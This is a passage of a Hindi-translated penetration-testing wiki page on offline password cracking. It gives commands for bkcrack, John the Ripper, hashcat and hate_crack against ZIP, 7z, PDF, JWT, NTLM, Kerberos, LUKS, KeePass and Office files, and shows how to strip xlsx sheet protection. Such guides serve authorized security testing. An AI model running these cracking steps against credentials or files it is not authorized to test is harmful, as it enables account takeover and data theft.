जब आपको एन्क्रिप्शन से पहले स्ट्रीम के कम-से-कम 12 बाइट पता हों, जिनमें लगातार 8 बाइट शामिल हों, तो **ZipCrypto** प्रविष्टियों पर [`bkcrack`](https://github.com/kimci86/bkcrack) का उपयोग करें। स्टोर की गई प्रविष्टि में मूल फ़ाइल के बाइट उसी स्ट्रीम के रूप में दिखाई देते हैं। DEFLATE प्रविष्टि के लिए, केवल मूल फ़ाइल जानना काफ़ी नहीं है: इस हमले के लिए मेल खाते संपीड़ित बाइट चाहिए, जो कंप्रेसर और उसकी सेटिंग पर निर्भर करते हैं। `bkcrack` आंतरिक कुंजियाँ पुनर्प्राप्त करता है; मूल पासवर्ड पुनर्प्राप्त करना वैकल्पिक है।<sup>[[16]](#references)[[17]](#references)</sup> संरचनात्मक ZIP विश्लेषण के लिए [ZIP ट्रिक्स](../generic-methodologies-and-resources/basic-forensic-methodology/specific-software-file-type-tricks/zips-tricks.md) देखें।

```bash
bkcrack -L encrypted.zip  # identify ZipCrypto and Store/Deflate entries
# Stored member: known.txt contains the member's original bytes (or a known prefix).
bkcrack -C encrypted.zip -c entry.txt -p known.txt
# Deflated member: matching.zip must contain the same compressed stream.
bkcrack -C encrypted.zip -c entry.txt -P matching.zip -p entry.txt
# Replace KEY0..KEY2 with the three recovered keys; assumes entries share a password.
bkcrack -C encrypted.zip -k KEY0 KEY1 KEY2 -D decrypted.zip
```

### 7z

```bash
cat /usr/share/wordlists/rockyou.txt | 7za t backup.7z
```

```bash
#Download and install requirements for 7z2john
wget https://raw.githubusercontent.com/magnumripper/JohnTheRipper/bleeding-jumbo/run/7z2john.pl
apt-get install libcompress-raw-lzma-perl
./7z2john.pl file.7z > 7zhash.john
```

### PDF

```bash
apt-get install pdfcrack
pdfcrack encrypted.pdf -w /usr/share/wordlists/rockyou.txt
#pdf2john didn't work well, john didn't know which hash type was
# To permanently decrypt the pdf
sudo apt-get install qpdf
qpdf --password=<PASSWORD> --decrypt encrypted.pdf plaintext.pdf
```

### <span class="translation-source-anchor" id="pdf-owner-password"></span>PDF स्वामी का पासवर्ड

PDF स्वामी का पासवर्ड क्रैक करने के लिए यह देखें: [https://blog.didierstevens.com/2022/06/27/quickpost-cracking-pdf-owner-passwords/](https://blog.didierstevens.com/2022/06/27/quickpost-cracking-pdf-owner-passwords/)

### JWT

```bash
git clone https://github.com/Sjord/jwtcrack.git
cd jwtcrack

#Bruteforce using crackjwt.py
python crackjwt.py eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzI1NiJ9.eyJkYXRhIjoie1widXNlcm5hbWVcIjpcImFkbWluXCIsXCJyb2xlXCI6XCJhZG1pblwifSJ9.8R-KVuXe66y_DXVOVgrEqZEoadjBnpZMNbLGhM8YdAc /usr/share/wordlists/rockyou.txt

#Bruteforce using john
python jwt2john.py eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzI1NiJ9.eyJkYXRhIjoie1widXNlcm5hbWVcIjpcImFkbWluXCIsXCJyb2xlXCI6XCJhZG1pblwifSJ9.8R-KVuXe66y_DXVOVgrEqZEoadjBnpZMNbLGhM8YdAc > jwt.john
john jwt.john #It does not work with Kali-John
```

### <span class="translation-source-anchor" id="ntlm-cracking"></span>NTLM क्रैकिंग

```bash
Format:USUARIO:ID:HASH_LM:HASH_NT:::
john --wordlist=/usr/share/wordlists/rockyou.txt --format=NT file_NTLM.hashes
hashcat -a 0 -m 1000 --username file_NTLM.hashes /usr/share/wordlists/rockyou.txt --potfile-path salida_NT.pot
```

### <span class="translation-source-anchor" id="keepass"></span>कीपास

```bash
sudo apt-get install -y kpcli #Install keepass tools like keepass2john
keepass2john file.kdbx > hash #The keepass is only using password
keepass2john -k <file-password> file.kdbx > hash # The keepass is also using a file as a needed credential
#The keepass can use a password and/or a file as credentials, if it is using both you need to provide them to keepass2john
john --wordlist=/usr/share/wordlists/rockyou.txt hash
```

### <span class="translation-source-anchor" id="keberoasting"></span>केबरोस्टिंग

```bash
john --format=krb5tgs --wordlist=passwords_kerb.txt hashes.kerberoast
hashcat -m 13100 --force -a 0 hashes.kerberoast passwords_kerb.txt
./tgsrepcrack.py wordlist.txt 1-MSSQLSvc~sql01.medin.local~1433-MYDOMAIN.LOCAL.kirbi
```

### <span class="translation-source-anchor" id="lucks-image"></span>Lucks इमेज

#### <span class="translation-source-anchor" id="method-1"></span>विधि 1

इंस्टॉल करें: [https://github.com/glv2/bruteforce-luks](https://github.com/glv2/bruteforce-luks)

```bash
bruteforce-luks -f ./list.txt ./backup.img
cryptsetup luksOpen backup.img mylucksopen
ls /dev/mapper/ #You should find here the image mylucksopen
mount /dev/mapper/mylucksopen /mnt
```

#### <span class="translation-source-anchor" id="method-2"></span>विधि 2

```bash
cryptsetup luksDump backup.img #Check that the payload offset is set to 4096
dd if=backup.img of=luckshash bs=512 count=4097 #Payload offset +1
hashcat -m 14600 -a 0 luckshash  wordlists/rockyou.txt
cryptsetup luksOpen backup.img mylucksopen
ls /dev/mapper/ #You should find here the image mylucksopen
mount /dev/mapper/mylucksopen /mnt
```

एक और Luks BF ट्यूटोरियल: [http://blog.dclabs.com.br/2020/03/bruteforcing-linux-disk-encription-luks.html?m=1](http://blog.dclabs.com.br/2020/03/bruteforcing-linux-disk-encription-luks.html?m=1)

### <span class="translation-source-anchor" id="mysql-1"></span>मायएसक्यूएल

```bash
#John hash format
<USERNAME>:$mysqlna$<CHALLENGE>*<RESPONSE>
dbuser:$mysqlna$112233445566778899aabbccddeeff1122334455*73def07da6fba5dcc1b19c918dbd998e0d1f3f9d
```

### <span class="translation-source-anchor" id="pgpgpg-private-key"></span>PGP/GPG निजी कुंजी

```bash
gpg2john private_pgp.key #This will generate the hash and save it in a file
john --wordlist=/usr/share/wordlists/rockyou.txt ./hash
```

### <span class="translation-source-anchor" id="cisco"></span>सिस्को

<figure><img src="../images/image (663).png" alt=""><figcaption></figcaption></figure>

### <span class="translation-source-anchor" id="dpapi-master-key"></span>DPAPI मास्टर कुंजी

[https://github.com/openwall/john/blob/bleeding-jumbo/run/DPAPImk2john.py](https://github.com/openwall/john/blob/bleeding-jumbo/run/DPAPImk2john.py) का उपयोग करें और फिर john

### <span class="translation-source-anchor" id="open-office-pwd-protected-column"></span>Office का पासवर्ड-संरक्षित कॉलम खोलें

यदि आपके पास ऐसा xlsx फ़ाइल है जिसमें कोई कॉलम पासवर्ड से सुरक्षित है, तो आप उसे असुरक्षित कर सकते हैं:

- **इसे Google Drive पर अपलोड करें** और पासवर्ड अपने-आप हटा दिया जाएगा
- इसे **हटाने** के लिए **मैन्युअल रूप से**:

```bash
unzip file.xlsx
grep -R "sheetProtection" ./*
# Find something like: <sheetProtection algorithmName="SHA-512"
hashValue="hFq32ZstMEekuneGzHEfxeBZh3hnmO9nvv8qVHV8Ux+t+39/22E3pfr8aSuXISfrRV9UVfNEzidgv+Uvf8C5Tg" saltValue="U9oZfaVCkz5jWdhs9AA8nA" spinCount="100000" sheet="1" objects="1" scenarios="1"/>
# Remove that line and rezip the file
zip -r file.xls .
```

### <span class="translation-source-anchor" id="pfx-certificates"></span>PFX प्रमाणपत्र

```bash
# From https://github.com/Ridter/p12tool
./p12tool crack -c staff.pfx -f /usr/share/wordlists/rockyou.txt
# From https://github.com/crackpkcs12/crackpkcs12
crackpkcs12 -d /usr/share/wordlists/rockyou.txt ./cert.pfx
```

## <span class="translation-source-anchor" id="tools"></span>टूल

**हैश के उदाहरण:** [https://openwall.info/wiki/john/sample-hashes](https://openwall.info/wiki/john/sample-hashes)

### <span class="translation-source-anchor" id="hash-identifier"></span>हैश पहचानकर्ता

```bash
hash-identifier
> <HASH>
```

### <span class="translation-source-anchor" id="wordlists-1"></span>वर्डलिस्ट

- **रॉकयू**
- [**संभावित-शब्दसूचियाँ**](https://github.com/berzerk0/Probable-Wordlists)
- [**काओनाशी**](https://github.com/kaonashi-passwords/Kaonashi/tree/master/wordlists)
- [**Seclists - पासवर्ड**](https://github.com/danielmiessler/SecLists/tree/master/Passwords)

### <span class="translation-source-anchor" id="wordlist-generation-tools"></span>**वर्डलिस्ट बनाने के टूल**

- [**kwprocessor**](https://github.com/hashcat/kwprocessor): कॉन्फ़िगर करने योग्य आधार वर्णों, कीमैप और मार्गों वाला उन्नत कीबोर्ड-वॉक जनरेटर।

```bash
kwp64.exe basechars\custom.base keymaps\uk.keymap routes\2-to-10-max-3-direction-changes.route -o D:\Tools\keywalk.txt
```

### <span class="translation-source-anchor" id="john-mutation"></span>John म्यूटेशन

_**/etc/john/john.conf**_ पढ़ें और इसे कॉन्फ़िगर करें

```bash
john --wordlist=words.txt --rules --stdout > w_mutated.txt
john --wordlist=words.txt --rules=all --stdout > w_mutated.txt #Apply all rules
```

### Hashcat

#### <span class="translation-source-anchor" id="hashcat-attacks"></span>Hashcat हमले

- नियमों के साथ **वर्डलिस्ट हमला** (`-a 0`)

**Hashcat** में पहले से ही **नियमों वाला एक फ़ोल्डर** शामिल है, लेकिन आप [**यहाँ अन्य दिलचस्प नियम**](https://github.com/kaonashi-passwords/Kaonashi/tree/master/rules) पा सकते हैं।

```
hashcat.exe -a 0 -m 1000 C:\Temp\ntlm.txt .\rockyou.txt -r rules\best64.rule
```

#### <span class="translation-source-anchor" id="explain-and-profile-rule-files"></span>नियम फ़ाइलों की व्याख्या और प्रोफ़ाइल बनाना

Hashcat के नियम opcodes को बाएँ से दाएँ निष्पादित करते हैं। जब क्रियाएँ स्थान शून्य पर लागू होती हैं, तो इसे गलत पढ़ना आसान है: `^e ^h ^t` पहले `e`, फिर `h`, और फिर `t` को आगे जोड़ता है, इसलिए `password` को `thepassword` में बदल देता है। प्रतिस्थापन केस-संवेदी बाइट तुलनाएँ हैं, इसलिए `sa@` जैसा नियम बड़े अक्षर वाले `A` पर कोई प्रभाव नहीं डालता। अपरिचित नियमों पर GPU समय खर्च करने से पहले, उन्हें प्रतिनिधि छोटे अक्षरों, बड़े अक्षरों और मिश्रित केस वाले आधार-शब्दों पर जाँचें।<sup>[[6]](#references)[[9]](#references)</sup>

[HashcatRosetta](https://github.com/bandrel/HashcatRosetta) हर मध्यवर्ती उम्मीदवार दिखा सकता है और पूरी नियम फ़ाइल में opcode वितरण का सारांश दे सकता है। स्थिर opcode गणनाएँ बताती हैं कि कोई फ़ाइल मुख्यतः अक्षर जोड़ती है, आगे जोड़ती है, प्रतिस्थापित करती है या अक्षर हटाती है। वे यह साबित नहीं करतीं कि कोई नियम पासवर्ड क्रैक करेगा, लेकिन लक्ष्य आबादी में देखे गए पासवर्ड पैटर्न से मेल खाने वाला नियम-समूह चुनने में मदद करती हैं।<sup>[[6]](#references)[[9]](#references)</sup>

```bash
uv tool install git+https://github.com/bandrel/HashcatRosetta.git
hashcat-rosetta --explain '^e ^h ^t' --baseword password
hashcat-rosetta rules.rule --analyze-rules
```

#### <span class="translation-source-anchor" id="reduce-redundant-rules-with-debug-logs"></span>डिबग लॉग से दोहराए जाने वाले नियम कम करें

Hashcat का डिबग मोड नियम रूपांतरणों को सामान्य स्थिति और परिणाम आउटपुट से अलग दर्ज करता है। मोड `4` `baseword:rule:candidate` लिखता है; मोड `5` स्रोत वर्डलिस्ट जोड़ता है। हमेशा `--debug-file` स्पष्ट रूप से सेट करें। अन्यथा Hashcat अपनी प्रोफ़ाइल डायरेक्टरी में `hashcat.debugfile` खोलता है, और stdout को रीडायरेक्ट करने पर इन रिकॉर्ड के बजाय कंसोल स्ट्रीम कैप्चर होती है। डिबग फ़ाइलें जोड़ने के मोड में खोली जाती हैं, इसलिए नए मापन से पहले पुरानी फ़ाइल हटाएँ या रोटेट करें, और उसे सुरक्षित रखें क्योंकि उसमें सादे-पाठ वाले आधार-शब्द और उम्मीदवार होते हैं।<sup>[[7]](#references)[[8]](#references)[[9]](#references)</sup>

```bash
rm -f debug.txt
hashcat -m 1000 -a 0 --debug-mode 5 --debug-file debug.txt \
  -r rules.rule hashes.txt wordlist.txt
hashcat-rosetta debug.txt --rules --metric candidates --top 25
hashcat-rosetta debug.txt --basewords --detail
hashcat-rosetta debug.txt --wordlists --detail
hashcat-rosetta debug.txt --export report.json --format json
```

सबसे अधिक बार लागू किए गए नियम खोजने के लिए `frequency`, अलग-अलग इनपुट कवरेज मापने के लिए `basewords`, और अलग-अलग आउटपुट गिनने के लिए `candidates` का उपयोग करें। छँटाई शुरू करने के लिए उम्मीदवारों की रैंकिंग आमतौर पर सबसे अच्छा तरीका है, क्योंकि अक्सर लागू होने वाला नियम भी कई इनपुट को एक ही डुप्लिकेट उम्मीदवार में बदल सकता है। सबसे अधिक मूल्यवान नियमों को छोटी फ़ाइल में कॉपी करें, शेष हैश के विरुद्ध उसे फिर चलाएँ और दोनों रन की रिपोर्ट की तुलना करें। मोड `5` यह भी दिखाता है कि प्रत्येक स्रोत वर्डलिस्ट से उपयोगी आधार-शब्द मिलते हैं या नहीं; जब डेटा में कोलन के कारण स्वचालित पहचान अस्पष्ट हो, तो पार्सिंग बाध्य करने के लिए `--debug-mode 4` या `--debug-mode 5` का उपयोग करें।<sup>[[6]](#references)[[9]](#references)</sup>

- **वर्डलिस्ट संयोजक** हमला

Hashcat से **2 वर्डलिस्ट को मिलाकर 1 बनाया** जा सकता है।\
यदि सूची 1 में **"hello"** शब्द हो और दूसरी सूची में **"world"** और **"earth"** शब्दों वाली 2 पंक्तियाँ हों। `helloworld` और `helloearth` शब्द बनाए जाएँगे।

```bash
# This will combine 2 wordlists
hashcat.exe -a 1 -m 1000 C:\Temp\ntlm.txt .\wordlist1.txt .\wordlist2.txt

# Same attack as before but adding chars in the newly generated words
# In the previous example this will generate:
## hello-world!
## hello-earth!
hashcat.exe -a 1 -m 1000 C:\Temp\ntlm.txt .\wordlist1.txt .\wordlist2.txt -j $- -k $!
```

#### <span class="translation-source-anchor" id="grammar-driven-combinator-attacks-encrypted-office-example"></span>व्याकरण-आधारित संयोजक हमले (एन्क्रिप्ट किए गए Office का उदाहरण)

पासवर्ड लंबा हो सकता है और उसमें कई वर्ण-वर्ग हो सकते हैं, फिर भी यदि वह किसी ज्ञात व्याकरण का अनुसरण करता है, तो उसका **प्रभावी खोज-क्षेत्र** छोटा हो सकता है। किसी अधिकृत आकलन के दौरान प्राप्त एन्क्रिप्ट किए गए Office दस्तावेज़ के लिए, `office2john.py` पासवर्ड-सत्यापन रिकॉर्ड निकालता है; इससे ऑनलाइन लॉकआउट, थ्रॉटलिंग या MFA के बिना स्थानीय रूप से अनुमान लगाने की सुविधा मिलती है। यह दस्तावेज़ एन्क्रिप्शन को बायपास नहीं करता।<sup>[[2]](#references)[[5]](#references)</sup>

John द्वारा पहले जोड़े गए फ़ाइलनाम फ़ील्ड को हटाएँ, ताकि Hashcat को केवल सत्यापनकर्ता मिले:<sup>[[2]](#references)</sup>

```bash
python3 /path/to/office2john.py secrets.xlsx | sed 's/^[^:]*://' > office.hash
head -c 40 office.hash; echo
```

फ़ाइल एक्सटेंशन के बजाय निकाले गए प्रीफ़िक्स से `-m` चुनें। Hashcat `$office$*2007*`, `$office$*2010*` और `$office$*2013*` को क्रमशः `9400`, `9500` और `9600` मोड से जोड़ता है; पुराने `$oldoffice$0/$1` और `$oldoffice$3/$4` रिकॉर्ड क्रमशः `9700` और `9800` मोड इस्तेमाल करते हैं।<sup>[[3]](#references)</sup>

यदि पासवर्ड के पुनः उपयोग, नीतियों, संकेतों या उपयोगकर्ता को जानने वाले लोगों से मिली जानकारी से `<word><number><optional !><word>` जैसी व्याकरण-संरचना का पता चलता है, तो स्वतंत्र रूप से सूचीबद्ध किए जा सकने वाले प्रीफ़िक्स को बाईं शब्दसूची के रूप में तैयार करें। यह उदाहरण `0` से `99` तक की संख्याओं को जाँचता है; इस दायरे और रूपांतरणों को आकलन से मिले साक्ष्यों के अनुसार बदलें।<sup>[[5]](#references)</sup>

```bash
while IFS= read -r word; do
  for number in $(seq 0 99); do
    printf '%s%s\n%s%s!\n' "$word" "$number" "$word" "$number"
  done
done < words.txt > wordsAndNumbers.txt
```

Hashcat का अटैक मोड `1` दाईं शब्दसूची की हर पंक्ति को बाईं शब्दसूची की हर पंक्ति के अंत में जोड़ता है, इसलिए `L` और `R` पंक्तियों वाली फ़ाइलें, लागू किए गए किसी भी नियम से पहले, `L × R` संभावित संयोजन तैयार करती हैं। नीचे दिया गया कमांड विशेष रूप से पुराने `$oldoffice$3/$4` रिकॉर्ड के लिए है; अन्य Office फ़ॉर्मैट के लिए मोड बदलें।<sup>[[3]](#references)[[4]](#references)[[5]](#references)</sup>

```bash
hashcat -m 9800 -a 1 office.hash wordsAndNumbers.txt english-88k-upper.txt
```

यह प्रीप्रोसेसिंग पैटर्न अन्य ऑफ़लाइन-सत्यापन योग्य फ़ॉर्मैट पर भी लागू होता है: किसी एक घटक के लिए केवल संभावित बड़े-छोटे अक्षरों के रूप, तारीखें, विभाजक, अंक या विराम-चिह्न सूचीबद्ध करें, फिर पूरी निर्धारित लंबाई पर ब्रूट-फ़ोर्स करने के बजाय उसे शेष घटक के साथ मिलाएँ।<sup>[[4]](#references)[[5]](#references)</sup>

- **मास्क अटैक** (`-a 3`)

```bash
# Mask attack with simple mask
hashcat.exe -a 3 -m 1000 C:\Temp\ntlm.txt ?u?l?l?l?l?l?l?l?d

hashcat --help #will show the charsets and are as follows
? | Charset
===+=========
l | abcdefghijklmnopqrstuvwxyz
u | ABCDEFGHIJKLMNOPQRSTUVWXYZ
d | 0123456789
h | 0123456789abcdef
H | 0123456789ABCDEF
s | !"#$%&'()*+,-./:;<=>?@[\]^_`{|}~
a | ?l?u?d?s
b | 0x00 - 0xff

# Mask attack declaring custom charset
hashcat.exe -a 3 -m 1000 C:\Temp\ntlm.txt -1 ?d?s ?u?l?l?l?l?l?l?l?1
## -1 ?d?s defines a custom charset (digits and specials).
## ?u?l?l?l?l?l?l?l?1 is the mask, where "?1" is the custom charset.

# Mask attack with variable password length
## Create a file called masks.hcmask with this content:
?d?s,?u?l?l?l?l?1
?d?s,?u?l?l?l?l?l?1
?d?s,?u?l?l?l?l?l?l?1
?d?s,?u?l?l?l?l?l?l?l?1
?d?s,?u?l?l?l?l?l?l?l?l?1
## Use it to crack the password
hashcat.exe -a 3 -m 1000 C:\Temp\ntlm.txt .\masks.hcmask
```

#### <span class="translation-source-anchor" id="validate-hcmask-files-before-a-run"></span>रन शुरू करने से पहले `.hcmask` फ़ाइलों की जाँच करें

एक अमान्य पंक्ति वैध मास्कों के बीच छूट सकती है, इसलिए अटैक शुरू करने से पहले पूरी फ़ाइल और उसके अनुमानित कीस्पेस की जाँच करें। किसी भी मास्क के अमान्य होने पर HashcatRosetta विफल पंक्ति की सूचना देता है और गैर-शून्य स्टेटस लौटाता है, इसलिए यह जाँच स्क्रिप्ट या CI के लिए उपयुक्त है।<sup>[[6]](#references)[[9]](#references)</sup>

```bash
hashcat-rosetta masks.hcmask --verify-masks
```

मास्क फ़ाइलों को सामान्य CSV या टेक्स्ट पार्सर से नॉर्मलाइज़ न करें। Hashcat `?1` से `?8` तक के कस्टम कैरेक्टर सेट का समर्थन करता है, `#` को केवल तभी टिप्पणी मानता है जब वह पहला बाइट हो, और `?` टोकनों की व्याख्या करने से पहले एक ही पास में बैकस्लैश एस्केप हटाता है। इसलिए `#` से पहले की शुरुआती खाली जगह मास्क डेटा होती है, और एस्केपिंग यह बदल सकती है कि कोई क्रम शाब्दिक मान है या कैरेक्टर सेट टोकन।<sup>[[6]](#references)[[9]](#references)</sup>

- शब्दसूची + मास्क (`-a 6`) / मास्क + शब्दसूची (`-a 7`) अटैक

```bash
# Mask numbers will be appended to each word in the wordlist
hashcat.exe -a 6 -m 1000 C:\Temp\ntlm.txt \wordlist.txt ?d?d?d?d

# Mask numbers will be prepended to each word in the wordlist
hashcat.exe -a 7 -m 1000 C:\Temp\ntlm.txt ?d?d?d?d \wordlist.txt
```

#### <span class="translation-source-anchor" id="target-trained-hashcat-passes-with-hate_crack"></span>hate_crack के साथ लक्ष्य-आधारित Hashcat पास

[hate_crack](https://github.com/trustedsec/hate_crack) आपके पास हैश फ़ाइल होने और उसका Hashcat मोड पता होने के बाद स्थानीय Hashcat पास संचालित करता है। Hashcat को अलग से इंस्टॉल करना होगा। सबमॉड्यूल के साथ क्लोन करें, `make` चलाएँ, फिर एक इंटरैक्टिव सत्र शुरू करें; उदाहरण में मोड `1000` NTLM है, कोई सार्वभौमिक डिफ़ॉल्ट नहीं। मौजूदा क्लोन में PCFG और PRINCE-LING विकल्प इस्तेमाल करने से पहले `git submodule update --init --recursive` चलाना ज़रूरी है।<sup>[[13]](#references)[[14]](#references)</sup>

```bash
git clone --recurse-submodules https://github.com/trustedsec/hate_crack.git
cd hate_crack
make
hate_crack hashes.txt 1000
```

**पुनर्प्राप्त किए गए प्लेनटेक्स्ट से व्याकरण सीखें।** पहले शब्दकोश/नियम वाला पास चलाएँ, फिर लक्ष्य-संबंधी प्लेनटेक्स्ट पर `pcfg_cracker` को प्रशिक्षित करें। `config.json` में `pcfgRuleset` को प्रशिक्षित नियम-समुच्चय पर सेट करें और संभावित संरचनाओं को Hashcat में स्ट्रीम करने के लिए PCFG (मेनू `20`) चुनें, या व्याकरण-निर्देशित PRINCE आधार सूची बनाने के लिए PRINCE-LING (`21`) चुनें। दोनों जनरेटर पर `pcfgMaxCandidates` और `pcfgPrinceLingMaxCandidates` से सीमा लगाएँ; hate_crack आपके लिए व्याकरण को प्रशिक्षित नहीं करता। PCFG, आधार शब्द के साथ अंक और प्रतीक जैसी संरचनाओं की संभाव्यता सीखता है; यह [कॉम्बिनेटर उदाहरण](#grammar-driven-combinator-attacks-encrypted-office-example) में मौजूद स्थिर व्याकरण से अलग है।<sup>[[10]](#references)[[13]](#references)[[14]](#references)</sup>

```bash
cd pcfg_cracker
python3 trainer.py -t ../target-plaintexts.txt -r TARGET
cd ..
# Set pcfgRuleset to TARGET in config.json, then select 20 or 21.
hate_crack hashes.txt 1000
```

**ज्ञात पासवर्ड से नियम उलटे क्रम में निकालें।** Spoonman (मेनू `22`) एक प्लेनटेक्स्ट कॉर्पस लेता है, जिसमें वर्तमान सत्र की गैर-खाली `.out` फ़ाइल भी शामिल है, और उससे लोअरकेस अक्षरों वाले बेसवर्ड तथा ऐसे Hashcat नियम निकालता है जो देखे गए पासवर्ड फिर से बनाते हैं। यह नियमों को इस आधार पर क्रम देता है कि वे कॉर्पस के कितने पासवर्ड फिर से बना सकते हैं। शीर्ष 50% कवरेज वाले स्तर से शुरू करें और तभी आगे बढ़ें जब जोड़ा गया कीस्पेस उचित हो; जब कवरेज की सीमा म्यूटेशन के बजाय अनुपस्थित स्टेम हो, तो निकाले गए बेसवर्ड को अन्य प्रासंगिक वर्डलिस्ट के साथ मिलाएँ। Hashcat हर नियम में अधिकतम 31 फ़ंक्शन स्वीकार करता है और इसका पोज़िशन वर्णमाला केवल `0`–`35` इंडेक्स तक पहुँचती है; जब किसी पासवर्ड को एन्कोड नहीं किया जा सकता, तो Spoonman अक्षरशः बेसवर्ड और नो-ऑप नियम का उपयोग करता है। बहुत बड़े कॉर्पस इसकी सीमित-मेमोरी काउंटर सीमा तक पहुँच सकते हैं, इसलिए पूरी तरह पुनर्निर्माण मान लेने के बजाय दिखाई गई कवरेज देखें। आउटपुट को स्वतंत्र रूप से दोबारा इस्तेमाल करने से पहले [Hashcat के नियमों का व्यवहार](#explain-and-profile-rule-files) देखें।<sup>[[12]](#references)[[13]](#references)[[14]](#references)</sup>

**उपलब्ध साक्ष्य के अनुसार जनरेटर चुनें।** OMEN (`13`) पासवर्ड सूची से एक कैरेक्टर-ट्रांज़िशन मॉडल प्रशिक्षित करता है और `omenMaxCandidates` की सीमा तक, संभाव्यता क्रम में उम्मीदवारों की सूची बनाता है। इसके बजाय Markov brute force (`15`) वर्तमान `.out` क्रैक या चुनी हुई सूची से `.hcstat2` तालिका बना सकता है और लंबाई की वृद्धिशील सीमा जाँच सकता है। जब लक्ष्य से जुड़ी जानकारी पासवर्ड के बजाय गद्य में हो, तो N-gram (`16`) gzip इनपुट सहित कॉर्पस को `ngramX.bin` में देता है; इसका डिफ़ॉल्ट समूह आकार तीन है। ये विकल्प हैं, एक ही उम्मीदवार सूची की तीन प्रतियाँ नहीं।<sup>[[11]](#references)[[13]](#references)[[14]](#references)</sup>

**केवल छोटे, संभाव्य पूल का विस्तार करें।** Permutation (`17`) हर इनपुट शब्द के सभी अक्षरों का क्रम बदलता है, इसलिए आठ अक्षरों वाला एक शब्द भी `8!` क्रम बनाता है। Combipow (`19`) छोटे पासफ़्रेज़ शब्द-पूल से गैर-खाली उपसमुच्चय संयोजन निकालता है; `-s` रिक्त स्थान जोड़ता है और यह टूल 63 से अधिक इनपुट पंक्तियाँ अस्वीकार करता है। Combinator (`6`) `--sepFill` के ज़रिए विभाजकों के साथ कई वर्डलिस्ट जोड़ सकता है; सामान्य दो-सूची संयोजन ऊपर दिए गए [नेटिव Hashcat कॉम्बिनेटर](#hashcat-attacks) से किया जा सकता है।<sup>[[13]](#references)[[14]](#references)</sup>

**फ़ीडबैक हमलों के लिए बजट तय करें।** Fingerprint (`5`) हर राउंड में पूरे कॉर्पस का फिर से विस्तार करने के बजाय, नए क्रैक हुए पासवर्ड को बढ़ती हुई फ़्रैगमेंट लंबाइयों के साथ क्रमिक रूप से विस्तारित करता है; इसका संयोजन कीस्पेस थ्रेशोल्ड बहुत बड़े `-a 1` पास को छोड़ देता है। Hybrid (`7`) व्यापक `?a` प्रीपेंड/अपेंड मास्क से पहले कम खर्च वाले `?s?d` डेकोरेशन आज़माता है; `hcatHybridMaxRuntime` रन की अवधि सीमित करता है। यह इसलिए महत्वपूर्ण है क्योंकि हाइब्रिड पास की लागत वर्डलिस्ट के आकार और मास्क स्पेस के गुणनफल के बराबर होती है; इसलिए बड़ी सूची पर व्यापक मास्क शुरुआती पासों से कहीं अधिक भारी हो सकता है।<sup>[[13]](#references)[[14]](#references)</sup>

**स्थानीय LLM से पुनर्प्राप्त पासवर्डों के आधार पर उम्मीदवार बनाएँ।** शुरुआती पास से गैर-खाली `<hashfile>.out` मिलने के बाद, hate_crack का LLM हमला (मुख्य मेनू `12`, **क्रैक किए गए पासवर्ड** उपमेनू `3`) लक्ष्य-विशिष्ट बेसवर्ड, वर्ष, प्रत्यय और अक्षर-रूप का अनुमान लगा सकता है, फिर Hashcat को नए उम्मीदवार भेज सकता है। छोटे कॉर्पस में मॉडल प्रॉम्प्ट के भीतर पुनर्प्राप्त प्लेनटेक्स्ट शामिल हो सकते हैं; बड़े कॉर्पस के आँकड़ों का सारांश बनाया जाता है। यह केवल ऊपर दिए गए तयशुदा [नियमों](#explain-and-profile-rule-files) या [मास्कों](#hashcat-attacks) को दोहराने के बजाय, देखी गई परंपराओं को सामान्यीकृत करता है।<sup>[[13]](#references)[[14]](#references)</sup>

hate_crack की `.env` फ़ाइल में पहले से सर्व किए जा रहे स्थानीय Ollama मॉडल को कॉन्फ़िगर करें; यह मॉडल को अपने-आप डाउनलोड नहीं करता। `OLLAMA_NO_CLOUD=true` क्लाउड-टैग वाले मॉडल और बाहरी एंडपॉइंट पते अस्वीकार करता है। केवल localhost एंडपॉइंट पर्याप्त नहीं है: Ollama `-cloud` मॉडल को दूरस्थ रूप से प्रॉक्सी कर सकता है, और प्रॉम्प्ट में पुनर्प्राप्त प्लेनटेक्स्ट या कॉर्पस के आँकड़े हो सकते हैं। यह सेटिंग फिर भी निजी-नेटवर्क एंडपॉइंट की अनुमति देती है और ट्रांसपोर्ट प्रॉक्सी की संभावना को ख़ारिज नहीं कर सकती, इसलिए क्लाइंट डेटा भेजने से पहले इन्फ़रेंस पथ की पुष्टि करें।<sup>[[13]](#references)[[14]](#references)[[15]](#references)</sup>

```dotenv
LLM_BACKEND=ollama
OLLAMA_HOST=localhost:11434
OLLAMA_MODEL=qwen3:4b-instruct
OLLAMA_NO_CLOUD=true
```

```bash
hate_crack hashes.txt 1000
# Select 12 (LLM Attack), then 3 (Cracked passwords).
```

बड़ा बजट देने से पहले उम्मीदवारों की उपज की तुलना कम खर्च वाले नियम, मास्क और लक्ष्य-प्रशिक्षित पासों से करें। मॉडल अनुमान बनाता है; Hashcat फिर भी उन्हें हैश के विरुद्ध जाँचता है।<sup>[[13]](#references)[[14]](#references)</sup>

#### <span class="translation-source-anchor" id="hashcat-modes"></span>Hashcat मोड

```bash
hashcat --example-hashes | grep -B1 -A2 "NTLM"
```

Linux हैश क्रैक करना - /etc/shadow फ़ाइल

```
 500 | md5crypt $1$, MD5(Unix)                          | Operating-Systems
3200 | bcrypt $2*$, Blowfish(Unix)                      | Operating-Systems
7400 | sha256crypt $5$, SHA256(Unix)                    | Operating-Systems
1800 | sha512crypt $6$, SHA512(Unix)                    | Operating-Systems
```

Windows हैश क्रैक करना

```
3000 | LM                                               | Operating-Systems
1000 | NTLM                                             | Operating-Systems
```

आम एप्लिकेशन हैश क्रैक करना

```
  900 | MD4                                              | Raw Hash
    0 | MD5                                              | Raw Hash
 5100 | Half MD5                                         | Raw Hash
  100 | SHA1                                             | Raw Hash
10800 | SHA-384                                          | Raw Hash
 1400 | SHA-256                                          | Raw Hash
 1700 | SHA-512                                          | Raw Hash
```



## <span class="translation-source-anchor" id="references"></span>संदर्भ

- [1] [GoBruteforcer के अंदर: AI-जनित सर्वर डिफ़ॉल्ट, कमज़ोर पासवर्ड और क्रिप्टो-केंद्रित अभियान](https://research.checkpoint.com/2026/inside-gobruteforcer-ai-generated-server-defaults-weak-passwords-and-crypto-focused-campaigns/)
- [2] [John the Ripper के `office2john.py` कन्वर्टर का सोर्स कोड](https://github.com/openwall/john/blob/bleeding-jumbo/run/office2john.py)
